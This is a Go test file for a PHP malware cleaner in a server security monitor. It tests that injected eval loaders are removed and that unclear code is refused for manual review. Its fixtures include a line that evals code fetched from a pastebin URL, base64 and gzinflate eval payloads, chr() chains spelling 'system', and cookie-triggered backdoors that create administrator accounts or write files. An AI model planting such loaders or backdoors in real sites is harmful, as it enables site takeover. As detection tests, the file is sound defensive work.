package checks

import (
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
)

const remoteLoaderLine = "eval(base64_decode(file_get_contents('https://pastebin.com/raw/AbCd1234')));"

// autoCleanSample runs the automatic response on an infected theme file and
// returns what it leaves there.
func autoCleanSample(t *testing.T, content string) string {
	t.Helper()
	withActionSink(t)
	withAutoRespQuarantineDir(t, filepath.Join(t.TempDir(), "quarantine"))
	path := themeFile(t, content)
	res := analyzePHPContent(path)
	if res.check != "obfuscated_php" || res.severity != alert.Critical {
		t.Fatalf("setup: not a critical obfuscated_php finding: %+v", res)
	}
	AutoQuarantineFiles(restoreResponseConfig(t), []alert.Finding{{Severity: res.severity, Check: res.check, FilePath: path, Message: "x"}})
	got, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	return string(got)
}

const shopExportBlock = `<?php
/**
 * Plugin Name: Shop Export
 */
class Shop_Export {
	private $key;
	public function __construct() {
		$this->key = base64_decode( get_option( 'shop_export_key' ) );
		add_action( 'admin_menu', array( $this, 'menu' ) );
	}
	public function menu() {
		add_menu_page( 'Export', 'Export', 'manage_options', 'shop-export', '__return_true' );
	}
}
`

// The cleaner cannot tell what a decoder in a suspect block or a character chain
// hides. It leaves such a file as it is, and the finding with it.
func TestAutoCleanLeavesFileWithUnreadableSiteCode(t *testing.T) {
	for name, content := range map[string]string{
		"decoding first block": shopExportBlock + "?>\n<?php\n$export = new Shop_Export();\n" + remoteLoaderLine + "\n",
		"character table": "<?php\nfunction site_remove_accents( $string ) {\n" +
			"\t$chars['in'] = chr(128).chr(131).chr(138).chr(142).chr(154).chr(158);\n" +
			"\t$chars['out'] = 'EfSZsz';\n\treturn strtr( $string, $chars['in'], $chars['out'] );\n}\n" + remoteLoaderLine + "\n",
	} {
		t.Run(name, func(t *testing.T) {
			if got := autoCleanSample(t, content); got != content {
				t.Fatalf("file changed:\n%s", got)
			}
			path := themeFile(t, content)
			finding := alert.Finding{Severity: alert.Critical, Check: "obfuscated_php", FilePath: path, Message: "x"}
			actions := AutoQuarantineFiles(restoreResponseConfig(t), []alert.Finding{finding})
			if len(actions) != 1 || actions[0].RemediationStatus != "refused" {
				t.Fatalf("want one refusal, got %+v", actions)
			}
			if res := analyzePHPContent(path); res.check != "obfuscated_php" || res.severity != alert.Critical {
				t.Fatalf("finding cleared: %+v", res)
			}
		})
	}
}

// Only a block that is nothing but the injection may go as a whole.
func TestSurgicalCleanRemovesOnlyTheInjectionBeforeSiteCode(t *testing.T) {
	encoded := strings.Repeat("QUJDREVGRw==", 20)
	for name, tc := range map[string]struct{ content, want string }{
		"encoded eval": {
			"<?php @eval(base64_decode('" + encoded + "')); ?><?php echo 'site';\n",
			"<?php echo 'site';\n",
		},
		"decoder and call": {
			"<?php $x = base64_decode('" + encoded + "'); eval($x); ?>\n<?php echo 'site';\n",
			"<?php echo 'site';\n",
		},
		"eval above settings": {
			"<?php\n$host = 'db.example';\neval(base64_decode('" + encoded + "'));\n?>\n<?php echo $host;\n",
			"<?php\n$host = 'db.example';\n?>\n<?php echo $host;\n",
		},
		"plugin header": {
			"<?php\n/*\nPlugin Name: Shop\n*/\neval(base64_decode('" + encoded + "'));\n?>\n<?php echo 'site';\n",
			"<?php\n/*\nPlugin Name: Shop\n*/\n?>\n<?php echo 'site';\n",
		},
		"page output": {
			"<?php\neval(base64_decode('" + encoded + "'));\n?>\n<h1>Shop</h1>\n<?php ?>\n<?php echo 'site';\n",
			"<?php\n?>\n<h1>Shop</h1>\n<?php ?>\n<?php echo 'site';\n",
		},
	} {
		t.Run(name, func(t *testing.T) {
			got, _, err := surgicalClean([]byte(tc.content))
			if err != nil || got != tc.want {
				t.Fatalf("error %v, cleaned content:\n%s\nwant:\n%s", err, got, tc.want)
			}
		})
	}
}

// Code that stays because it could belong to the site must not leave with a
// "cleaned" report when it may be malware as well.
func TestSurgicalCleanRefusesKeptCodeThatMayHideMalware(t *testing.T) {
	encoded := strings.Repeat("QUJDREVGRw==", 20)
	word := func(s string) string {
		parts := make([]string, len(s))
		for i := range s {
			parts[i] = "chr(" + strings.TrimLeft(strings.Join([]string{string('0' + s[i]/100), string('0' + s[i]/10%10), string('0' + s[i]%10)}, ""), "0") + ")"
		}
		return strings.Join(parts, ".")
	}
	for name, content := range map[string]string{
		"loader in a hooked method": "<?php\nclass X { function a($p) { $z = base64_decode($p); $z(get_option('q')); } }\nadd_action('init', array(new X, 'a'));\n?>\n<?php echo 'site';\n" + remoteLoaderLine + "\n",
		"loader beside the eval":    "<?php\nfunction a($p) { $p(get_option('q')); }\n" + remoteLoaderLine + "\n?>\n<?php echo 'site';\n",
		"encoded page output":       "<?php echo base64_decode('PHNjcmlwdCBzcmM9Ly9ldmlsLmV4YW1wbGU+PC9zY3JpcHQ+'); ?>\n<?php echo 'site';\n" + remoteLoaderLine + "\n",
		"encoded variable":          "<?php $x = '" + encoded + "'; echo base64_decode($x); ?>\n<?php echo 'site';\n" + remoteLoaderLine + "\n",
		"chain in a property":       "<?php\nclass X { function a() { $this->f = " + word("system") + "; ($this->f)(get_option('c')); } }\necho 'site';\n" + remoteLoaderLine + "\n",
		"chain as page output":      "<?php\necho " + word("<script src=//evil.example>") + ";\necho 'site';\n" + remoteLoaderLine + "\n",
	} {
		t.Run(name, func(t *testing.T) {
			got, _, err := surgicalClean([]byte(content))
			if err == nil || !strings.Contains(err.Error(), "manual review required") {
				t.Fatalf("error %v, cleaned content:\n%s", err, got)
			}
		})
	}
}

func TestRemoveChrPackInjectionsNeedsExecution(t *testing.T) {
	const chain = "chr(115).chr(121).chr(115).chr(116).chr(101).chr(109)"
	for _, code := range []string{
		"eval(" + chain + ");",
		"$ok = @assert(trim(" + chain + "));",
		"call_user_func(" + chain + ", $_POST['c']);",
		"(" + chain + ")($_POST['c']);",
		"function f() { $f = " + chain + ";\n$f($_POST['c']); }",
		"$f = " + chain + ";\neval($f);",
		"$f = " + chain + "; $f($_POST['c']);",
		"eval(\"$f = " + chain + ";\");",
	} {
		out, removed := removeChrPackInjections("<?php\n" + code + "\n")
		if len(removed) == 0 || strings.Contains(out, "chr(") {
			t.Errorf("executed chain stays: %s", out)
		}
	}
	for _, code := range []string{
		"$t = " + chain + ";\necho strtr($s, $t, 'x');",
		"$t = " + chain + ";\n$table($s);\n$t2($s);",
		"if (system($cmd)) $t = " + chain + ";",
		"$t = " + chain + ";\nif (system($cmd)) { echo $t; }",
		"$db->exec(" + chain + ");",
		"return in_array($c, array(" + chain + "));",
		"// eval(" + chain + ");",
		"echo 'eval(" + chain + ");';",
	} {
		content := "<?php\n" + code + "\n"
		if out, removed := removeChrPackInjections(content); len(removed) != 0 || out != content {
			t.Errorf("site code changed: %v\n%s", removed, out)
		}
	}
}

// Injected blocks that hold several statements go as well, as long as nothing
// in them can be site code.
func TestRemovePrependInjectionProvesTheWholeBlock(t *testing.T) {
	const site = "?>\n<?php\necho $title, e( 'x' );\n"
	payload := "'" + strings.Repeat("QUJDREVGRw==", 20) + "'"
	for _, block := range []string{
		"/*a7b3c*/\n@include \"\\057hom\\145/al\\151ce/\\160ubl\\151c_h\\164ml/.\\143ach\\1451f.\\151co\";\n/*a7b3c*/",
		"$a = " + payload + "; eval(base64_decode($a));",
		"$d = urldecode('%62%61%73%65'); $f = $d[3] . $d[0]; $f .= $d[1]; eval($f(" + payload + ")); /* base64_decode */",
		"error_reporting(0); @ini_set('display_errors', 0); eval(gzinflate(base64_decode(" + payload + ")));",
		"function zx($s) { return gzinflate(base64_decode($s)); } eval(zx(" + payload + "));",
		"if (isset($_POST['p'])) { $p = base64_decode($_POST['p']); eval($p); } // " + payload,
	} {
		content := "<?php " + block + "\n" + site
		if out, removed := removePrependInjection(content); len(removed) != 1 || out != strings.TrimPrefix(site, "?>\n") {
			t.Errorf("injected block stays: %s", out)
		}
	}
	eval := " eval(base64_decode(" + payload + "));"
	for _, block := range []string{
		"$host = 'db.example';" + eval,
		"$cfg['host'] = 'db.example'; $cfg['port'] = 1;" + eval,
		"$cfg = array('host' => 'db.example');" + eval,
		"$title = " + payload + "; eval(base64_decode($title));",
		"function e($s) { return str_replace('<', '', $s); } eval(e(base64_decode(" + payload + ")));",
		"function zx($s) { return strrev($s); }" + eval,
		"ini_set('memory_limit', '256M');" + eval,
		"error_reporting(E_ALL);" + eval,
		"return array('host' => 'db.example');" + eval,
		"define('HOST', 'db.example');" + eval,
		"class Shop {}" + eval,
		"$$name = 1;" + eval,
		"`touch cache`;" + eval,
		"echo 'Shop';" + eval,
		"@include $path; $x = base64_decode(" + payload + "); echo $x;",
		"@include 'config.php';" + eval,
		"$logo = base64_decode(" + payload + ");",
		"$\xe9t = base64_decode(" + payload + ");",
	} {
		content := "<?php " + block + "\n" + site
		if out, removed := removePrependInjection(content); len(removed) != 0 || out != content {
			t.Errorf("site block removed: %s", block)
		}
	}
}

// A comment runs nothing, so it must not stop the cleanup.
func TestAutoCleanIgnoresCharacterChainInComment(t *testing.T) {
	const site = "<?php\n// chr(1).chr(2).chr(3).chr(4).chr(5)\nfunction a($cb) { return $cb(1); }\necho 'site';\n"
	if got := autoCleanSample(t, site+remoteLoaderLine+"\n"); got != site {
		t.Fatalf("want only the injected line gone, file is now:\n%s", got)
	}
}

// siteBlock returns a file whose first PHP block runs code and whose second
// block holds a line the cleaner can remove.
func siteBlock(code string) string {
	return "<?php " + code + " ?>\n<?php echo 'site';\n" + remoteLoaderLine + "\n"
}

// A backdoor in the first block must not stay behind a "cleaned" report when
// the cleaner cannot prove that the block is an injection.
func TestAutoCleanRefusesBackdoorInKeptFirstBlock(t *testing.T) {
	for name, code := range map[string]string{
		"object injection": "if (isset($_COOKIE['zq'])) { $o = unserialize(base64_decode($_COOKIE['zq'])); }",
		"file writer":      "if (isset($_POST['f'])) { (new SplFileObject($_POST['f'], 'w'))->fwrite(base64_decode($_POST['d'])); }",
		"administrator":    "if (isset($_COOKIE['zq'])) { $u = wp_create_user('support', base64_decode($_COOKIE['zq'])); $u = new WP_User($u); $u->set_role('administrator'); }",
		"mail relay":       "if (isset($_POST['to'])) { mail($_POST['to'], $_POST['s'], base64_decode($_POST['m'])); }",
		"open redirect":    "if (isset($_COOKIE['zq'])) { header('Location: ' . base64_decode($_COOKIE['zq'])); exit; }",
	} {
		t.Run(name, func(t *testing.T) {
			content := siteBlock(code)
			if got := autoCleanSample(t, content); got != content {
				t.Fatalf("file changed although the backdoor stays:\n%s", got)
			}
		})
	}
}

func TestSurgicalCleanRefusesUnclearFirstBlock(t *testing.T) {
	const pad = " // base64_decode qwertyuiopasdfghjklzxcvbnm QWERTYUIOP 0123456789"
	for name, code := range map[string]string{
		"file read":             "echo file_get_contents(base64_decode($_GET['f']));",
		"query":                 "mysqli_query($db, base64_decode($_POST['q']));",
		"stored redirect":       "header('Location: ' . base64_decode(get_option('zq')));",
		"stored query":          "$wpdb->query(base64_decode(get_option('zq')));",
		"plain cookie login":    "if ($_COOKIE['k'] === 'x') { wp_set_auth_cookie(1); }" + pad,
		"login without request": "add_action('init', 'zq'); function zq() { wp_set_current_user(1); }" + pad,
		"role on init":          "$u = new WP_User(7); $u->set_role('administrator');" + pad,
		"files":                 "$z = $_FILES['f']['tmp_name'];" + pad,
		"raw body":              "$wpdb->query(file_get_contents('ph' . 'p://input'));" + pad,
		"filter":                "$wpdb->query(filter_input(INPUT_GET, 'q'));" + pad,
		"variable name":         "$n = '_CO' . 'OKIE'; $wpdb->query($$n['q']);" + pad,
		"escaped text":          "echo \"\\x3c\\x73cript src=//evil.example>\";" + pad,
		"printed":               "echo base64_decode(get_option('zq'));" + pad,
		"short echo":            "?><?= $a = base64_decode(get_option('zq')) ?>\n<?php $b = 1;" + pad,
		"printed variable":      "$a = base64_decode(get_option('zq')); echo $a;" + pad,
		"interpolated":          "$a = base64_decode(get_option('zq')); echo \"<p>$a</p>\";" + pad,
		"braced name":           "$a = base64_decode(get_option('zq')); echo \"<p>${a}</p>\";" + pad,
		"copied":                "$a = base64_decode(get_option('zq')); $b = trim($a); $c = $b . 'x'; echo $c;" + pad,
		"alias":                 "$b = &$a; $a = base64_decode(get_option('zq')); echo $b;" + pad,
		"array element":         "$a['k'] = base64_decode(get_option('zq')); foreach ($a as $v) echo $v;" + pad,
		"object":                "$a = new stdClass; $a->k = base64_decode(get_option('zq')); foreach ($a as $v) echo $v;" + pad,
		"property":              "class A { private $k; function a() { $this->k = base64_decode(get_option('zq')); } function b($c) { return $c . $this->k; } }" + pad,
		"printed object":        "class A { private $k; function a() { $this->k = base64_decode(get_option('zq')); } function b() { foreach ($this as $v) echo $v; } }" + pad,
		"public property":       "class A { public $k; function a() { $this->k = base64_decode(get_option('zq')); } } $a = new A; foreach ($a as $v) echo $v;" + pad,
		"static property":       "class A { static $k; function a() { self::$k = base64_decode(get_option('zq')); echo A::$k; } }" + pad,
		"filter result":         "add_filter('the_content', 'zq'); function zq($c) { return $c . base64_decode(get_option('zq')); }" + pad,
		"decoder as filter":     "add_filter('option_zq', 'base64_decode');" + pad,
		"by reference":          "function zq(&$a) { $a = base64_decode(get_option('zq')); } zq($b); echo $b;" + pad,
		"global":                "function zq() { global $a; $a = base64_decode(get_option('zq')); } zq(); echo $a;" + pad,
		"read as global":        "$a = base64_decode(get_option('zq')); function zq() { global $b, $a; echo $a; }" + pad,
		"captured":              "$a = base64_decode(get_option('zq')); add_action('wp_footer', function () use ($a) { echo $a; });" + pad,
		"captured by reference": "$z = function () use (&$a) { $a = base64_decode(get_option('zq')); }; echo $a;" + pad,
		"compact":               "$a = base64_decode(get_option('zq')); $b = compact('a'); echo $b['a'];" + pad,
		"named argument":        "echo str_replace(replace: '', subject: 'x', search: 'y') . strtr(string: 'a', to: base64_decode(get_option('zq')), from: 'a');" + pad,
		"assigned in a call":    "echo strlen($a = base64_decode(get_option('zq'))), $a;" + pad,
		"own function":          "namespace X; function strlen($s) { echo $s; } strlen(base64_decode(get_option('zq')));" + pad,
		"list":                  "list($a) = array(base64_decode(get_option('zq'))); echo $a;" + pad,
		"call in a string":      "$a = base64_decode(get_option('zq')); echo strlen(\"{$b->show($a)}\");" + pad,
		"returned assignment":   "function zq() { return $a = base64_decode(get_option('zq')); }" + pad,
		"capability row":        "update_user_meta(7, 'wp_capabilities', array('administrator' => true));" + pad,
		"other decoder":         "$a = openssl_decrypt(get_option('zq'), 'aes-256-ctr', 'k'); echo $a;" + pad,
		"stored only":           "$a = base64_decode(get_option('zq')); $n = strlen($a);" + pad,
		"echoed compound":       "$a = base64_decode(get_option('zq')); echo $a .= '';" + pad,
		"copied compound":       "$a = base64_decode(get_option('zq')); $b = $a .= ''; echo $b;" + pad,
		"alias made before":     "$a = &$b; $a = base64_decode(get_option('zq')); echo $b;" + pad,
		"global after if":       "$a = base64_decode(get_option('zq')); function s() { if (1) global $a; echo $a; } s();" + pad,
		"signing key":           "class A { private $k; function a() { $this->k = trim( base64_decode( get_option( 'key' ) ) ); } function b( $d, $s ) { return hash_equals( $s, hash_hmac( 'sha256', $d, $this->k ) ); } }" + pad,
		"length check":          "$raw = base64_decode(get_option('key')); if (strlen($raw) < 32) { $ok = false; } $raw = '';" + pad,
		"other key":             "$c['key'] = base64_decode(get_option('key')); $c['name'] = 'Shop'; echo $c['name'];" + pad,
		// The injected eval goes, and with it all that made the block suspect.
		"login beside the eval":  "\n" + remoteLoaderLine + "\nif ($_COOKIE['k'] === 'x') { wp_set_auth_cookie(1); }",
		"markup beside the eval": "\n" + remoteLoaderLine + "\necho \"\\x3c\\x73cript src=//evil.example>\";",
		"data beside the eval":   "\n" + remoteLoaderLine + "\n$z = '" + strings.Repeat("QUJDREVGRw==", 20) + "';",
		"end tag in a comment":   "/* base64_decode qwertyuiopasdfghjklzxcvbnm QWERTYUIOP 0123456789 ?><?php */ wp_set_auth_cookie(1);",
	} {
		t.Run(name, func(t *testing.T) {
			got, _, err := surgicalClean([]byte(siteBlock(code)))
			if err == nil || !strings.Contains(err.Error(), "manual review required") {
				t.Fatalf("error %v, cleaned content:\n%s", err, got)
			}
		})
	}
	// The decoder in a comment keeps the block unclear, so the block may
	// serve the request data that a later block reads.
	helper := "function zq($s) { global $wpdb; return $wpdb->get_results($s); }" + pad
	content := strings.Replace(siteBlock(helper), "echo 'site';", "print_r(zq($_POST['s']));", 1)
	if got, _, err := surgicalClean([]byte(content)); err == nil {
		t.Fatalf("helper for a later block stays:\n%s", got)
	}
}

// A cleaned first block does not vouch for the blocks after it, also when
// another injected block stood before it.
func TestAutoCleanRefusesBackdoorAfterSuspectFirstBlock(t *testing.T) {
	const (
		first = "<?php $p='system'; $t='q7Z#kP@w9LmX';\n" + remoteLoaderLine + "\n?>\n<?php "
		hook  = "function h() { global $p; $p(get_option('q')); } add_action('init', 'h');"
		last  = " ?>\n<?php echo 'site';\n"
	)
	prepended := "<?php eval(base64_decode('" + strings.Repeat("QUJDREVGRw==", 20) + "')); ?>\n"
	for name, content := range map[string]string{
		"one infection":     first + hook + last,
		"second infection":  first + hook + last + remoteLoaderLine + "\n",
		"prepended as well": prepended + first + hook + last,
	} {
		t.Run(name, func(t *testing.T) {
			if got := autoCleanSample(t, content); got != content {
				t.Fatalf("file changed although the backdoor stays:\n%s", got)
			}
		})
	}
	site := first + "function h() { return get_option('blogname'); } add_action('init', 'h');" + last
	want := strings.Replace(site, remoteLoaderLine+"\n", "", 1)
	for name, content := range map[string]string{"ordinary function": site, "ordinary function, prepended": prepended + site} {
		t.Run(name, func(t *testing.T) {
			if got := autoCleanSample(t, content); got != want {
				t.Fatalf("want only the injection gone, file is now:\n%s", got)
			}
		})
	}
}

// Once the injected line is gone nothing in the block looks like malware, so
// the site's own request handling in later blocks is its own business.
func TestSurgicalCleanKeepsPlainSettingsBlock(t *testing.T) {
	content := "<?php\n$host = 'db.example';\neval(base64_decode('" + strings.Repeat("QUJDREVGRw==", 20) + "'));\n?>\n<?php echo esc_html($_GET['s']);\n"
	if got, _, err := surgicalClean([]byte(content)); err != nil || got != "<?php\n$host = 'db.example';\n?>\n<?php echo esc_html($_GET['s']);\n" {
		t.Fatalf("error %v, cleaned content:\n%s", err, got)
	}
}

// Only an operator can tell what a chain of chr() calls spells and where its
// value goes, so none may stay behind a "cleaned" report.
func TestSurgicalCleanRefusesKeptCharacterChain(t *testing.T) {
	var filled []string
	for _, c := range []byte("<script src=//evil.example/a.js></script>") {
		filled = append(filled, "chr("+strconv.Itoa(int(c))+")", "chr(1)")
	}
	const low = "chr(1).chr(2).chr(3).chr(4).chr(5)"
	for name, code := range map[string]string{
		"filler":          "echo str_replace(\"\\x01\", '', " + strings.Join(filled, ".") + ");",
		"filler in table": "$t = " + strings.Join(filled, ".") + ";\necho strtr($t, array(\"\\x01\" => ''));",
		"xor":             "$k = " + low + ";\n$d = 'x' ^ $k;\necho $d;",
		"inverted":        "echo ~(" + low + ");",
		"replacement":     "$k = " + low + ";\necho strtr('abcde', 'abcde', $k) ^ 'abcde';",
		"stored":          "update_option('zq', " + low + ");",
		"returned":        "function zq() { return " + low + "; }",
		"element":         "$t['a'] = " + low + ";\nforeach ($t as $v) { echo $v ^ 'abcde'; }",
		"constant":        "define('ZQ', " + low + ");",
		"second chain":    "$a = " + low + ";\n$b = " + low + ";\necho strtr('x', $a, 'y'), $b;",
		"octal":           "echo chr(074).chr(0163).chr(0143).chr(0162).chr(0151).chr(0160).chr(0164);",
		"hexadecimal":     "echo chr(0x3c).chr(0x73).chr(0x63).chr(0x72).chr(0x69).chr(0x70).chr(0x74);",
		"computed":        "echo chr(59+1).chr(114+1).chr(98+1).chr(113+1).chr(104+1);",
		"interpolated":    "echo \"{${eval('$x=" + low + ";')}}\";",
		"in a heredoc":    "echo <<<X\n{$t[" + low + "]}\nX;",
		"comment between": "echo chr/**/(1).chr(2)./**/chr(3).chr(4).chr(5);",
		"reference alias": "$a = &$b;\n$a = " + low + ";\necho $b;",
		"object property": "function zq($o) { $o->t = " + low + "; }\nzq($p);\necho $p->t;",
		"search":          "$t = " + low + ";\necho str_replace(array($t), '', $s);",
		"trim":            "echo trim($s, " + low + ");",
		"lookup":          "$t = " + low + ";\nif (strpos($t, $c) !== false) { echo 'x'; }",
		"property":        "class A { private $t; function a() { $this->t = " + low + "; } function b($s) { return strtr($s, $this->t, 'abcde'); } }",
		"quoted":          "$doc = '" + low + "';\necho $doc;",
	} {
		t.Run(name, func(t *testing.T) {
			got, _, err := surgicalClean([]byte("<?php\n" + code + "\necho 'site';\n" + remoteLoaderLine + "\n"))
			if err == nil || !strings.Contains(err.Error(), "manual review required") {
				t.Fatalf("error %v, cleaned content:\n%s", err, got)
			}
		})
	}
}

// Functions often share variable names. Only the function that holds a table
// can run it under that name.
func TestAutoCleanKeepsTableBesideUnrelatedVariable(t *testing.T) {
	const table = "$str = chr(128).chr(129).chr(130).chr(131).chr(132);"
	const site = "<?php\nfunction z($s) {\n" + table + "\nreturn strtr($s, $str, 'abcde');\n}\nfunction y($str) { return shell_exec(escapeshellcmd($str)); }\n"
	if got := autoCleanSample(t, site+remoteLoaderLine+"\n"); !strings.Contains(got, table) {
		t.Fatalf("character table deleted, file is now:\n%s", got)
	}
	for name, code := range map[string]string{
		"other function":  "function z($s) {\n" + table + "\nreturn strtr($s, $str, 'abcde'); }\nfunction y($str) { return shell_exec($str); }",
		"outside":         table + "\necho strtr($s, $str, 'abcde');\nfunction y($str) { return $str('x'); }",
		"earlier closure": "function z($s) {\n" + table + "\n$a = function ($str) { return $str(1); };\nreturn strtr($s, $str, 'abcde'); }",
		"assertion":       table + "\nassert(strlen($str) === 5);\necho strtr($s, $str, 'abcde');",
		"command filter":  table + "\nsystem(strtr($s, $str, 'abcde'));",
	} {
		content := "<?php\n" + code + "\n"
		if out, removed := removeChrPackInjections(content); len(removed) != 0 || out != content {
			t.Errorf("%s: site code changed: %v\n%s", name, removed, out)
		}
	}
	for name, code := range map[string]string{
		"nested block": "function z() {\n" + table + "\nif ($a) { foreach ($b as $c) { $str($c); } } }",
		"assert":       "function z() {\n" + table + "\nassert($str); }",
		"decoded":      table + "\neval(gzinflate($str));",
	} {
		if out, removed := removeChrPackInjections("<?php\n" + code + "\n"); len(removed) == 0 || strings.Contains(out, "chr(") {
			t.Errorf("%s: executed chain stays: %s", name, out)
		}
	}
	// A chain that another function runs is not followed, so it must not stay
	// behind a "cleaned" report.
	for name, code := range map[string]string{
		"global":    "$str = chr(1).chr(2).chr(3).chr(4).chr(5);\nfunction y() { global $str; $str('x'); }",
		"captured":  "function z() {\n" + table + "\nreturn function () use ($str) { eval($str); }; }",
		"reference": "function z(&$str) {\n" + table + "\n}\nz($f); $f('x');",
	} {
		if out, _, err := surgicalClean([]byte("<?php\n" + code + "\n" + remoteLoaderLine + "\n")); err == nil && strings.Contains(out, "chr(") {
			t.Errorf("%s: executed chain stays in a cleaned file:\n%s", name, out)
		}
	}
}

// A removed line can hold the tag that starts or ends the PHP code around it.
func TestSurgicalCleanKeepsTagsOfRemovedLines(t *testing.T) {
	double := "eval(base64_decode(base64_decode('" + strings.Repeat("QUJDREVGRw==", 8) + "')));"
	chain := "eval(chr(115).chr(121).chr(115).chr(116).chr(101).chr(109));"
	for name, tc := range map[string]struct{ content, want string }{
		"double decode":     {"<?php " + double + "\n$host = 'db.example';\n", "<?php \n$host = 'db.example';\n"},
		"uppercase tag":     {"<?PHP\t" + double + "\r\n$host = 'db.example';\r\n", "<?PHP\t\n$host = 'db.example';\r\n"},
		"character chain":   {"<?php " + chain + "\n$host = 'db.example';\n", "<?php \n$host = 'db.example';\n"},
		"split chain":       {"<?php eval(\nchr(115).chr(121).chr(115).chr(116).chr(101)\n);\n$host = 'db.example';\n", "<?php \n$host = 'db.example';\n"},
		"packed":            {"<?php $f = pack('H*', '73797374656d'); eval($f);\n$host = 'db.example';\n", "<?php \n$host = 'db.example';\n"},
		"hex variable":      {"<?php $GLOBALS[\"\\x61\\x64\\x6d\\x69\"] = eval($q);\n$host = 'db.example';\n", "<?php \n$host = 'db.example';\n"},
		"end tag":           {"<?php\n$host = 'db.example';\n" + double + " ?>\n<h1>Shop</h1>\n", "<?php\n$host = 'db.example';\n?>\n<h1>Shop</h1>\n"},
		"include, end tag":  {"<?php\n$host = 'db.example';\n@include('/tmp/x.php'); ?>\n<h1>Shop</h1>\n", "<?php\n$host = 'db.example';\n?>\n<h1>Shop</h1>\n"},
		"page text on line": {"<h1>My Shop</h1><?php " + double + " ?><p>x</p>\n<?php echo 'site';\n", "<h1>My Shop</h1><?php ?><p>x</p>\n<?php echo 'site';\n"},
		"echo tag":          {"<h1>My <?= base64_decode(base64_decode('" + strings.Repeat("QUJDREVGRw==", 8) + "')) ?>Shop</h1>\n<?php echo 'site';\n", "<h1>My Shop</h1>\n<?php echo 'site';\n"},
		"block on own line": {"<h1>Shop</h1>\n<?php " + double + " ?>\n<?php echo 'site';\n", "<h1>Shop</h1>\n<?php echo 'site';\n"},
		"own line":          {"<?php\n" + double + "\n$host = 'db.example';\n", "<?php\n$host = 'db.example';\n"},
	} {
		t.Run(name, func(t *testing.T) {
			got, _, err := surgicalClean([]byte(tc.content))
			if err != nil || got != tc.want {
				t.Fatalf("error %v, cleaned content:\n%s\nwant:\n%s", err, got, tc.want)
			}
		})
	}
}

// Taking a line out must not change how PHP reads the rest of the file.
func TestSurgicalCleanRefusesRemovalThatChangesTheRest(t *testing.T) {
	encoded := strings.Repeat("QUJDREVGRw==", 20)
	double := "eval(base64_decode(base64_decode('" + encoded + "')));"
	const (
		admin = "if (isset($_COOKIE['zq'])) { $u = wp_create_user('support', base64_decode($_COOKIE['zq'])); $u = new WP_User($u); $u->set_role('administrator'); }"
		last  = " ?>\n<?php echo 'site';\n"
	)
	for name, content := range map[string]string{
		"page text between blocks": "<?php $a = 'x'; ?>\n<p>" + double + "</p>\n<?php " + admin + last,
		"page text before code":    "<?php\n" + double + "\n?>\n<p>" + double + "</p>\n<?php echo 'site';\n",
		"script in the page":       "<?php\n" + double + "\necho 'x';\n?>\n<script>var a = [\"\\x68\\x74\\x74\\x70\"]; retrieval(a);</script>\n",
		"start of an echo block":   "<?php $a = 'x'; ?>\n<?= base64_decode(base64_decode('" + encoded + "')), \"\n<?php " + admin + " //\";" + last,
		"echo block ends later":    "<?php echo 'site'; ?>\n<?= base64_decode(base64_decode('" + encoded + "')),\n'x' ?>\n",
		"start of a comment":       "<?php $a = 'x';\neval(base64_decode('" + encoded + "')); /*\n?>\n<?php " + admin + " /**/" + last,
		"XML declaration":          "<?xml version=\"1.0\" encoding=\"UTF-8\"?><?php " + double + " ?>\n<rss><?php echo 1; ?></rss>\n",
	} {
		t.Run(name, func(t *testing.T) {
			got, _, err := surgicalClean([]byte(content))
			if err == nil || !strings.Contains(err.Error(), "manual review required") {
				t.Fatalf("error %v, cleaned content:\n%s", err, got)
			}
		})
	}
	for name, tc := range map[string]struct{ content, want string }{
		"XML declaration on its own line": {"<?xml version=\"1.0\"?>\n<?php " + double + " ?>\n<rss><?php echo 1; ?></rss>\n", "<?xml version=\"1.0\"?>\n<rss><?php echo 1; ?></rss>\n"},
		"short tags":                      {"<?\n$host = 'db.example';\n" + double + "\necho $host;\n?>\n<h1>Shop</h1>\n", "<?\n$host = 'db.example';\necho $host;\n?>\n<h1>Shop</h1>\n"},
		"short tag on the line":           {"<? " + double + "\necho 'site';\n", "<?\necho 'site';\n"},
	} {
		t.Run(name, func(t *testing.T) {
			got, _, err := surgicalClean([]byte(tc.content))
			if err != nil || got != tc.want {
				t.Fatalf("error %v, cleaned content:\n%s\nwant:\n%s", err, got, tc.want)
			}
		})
	}
}
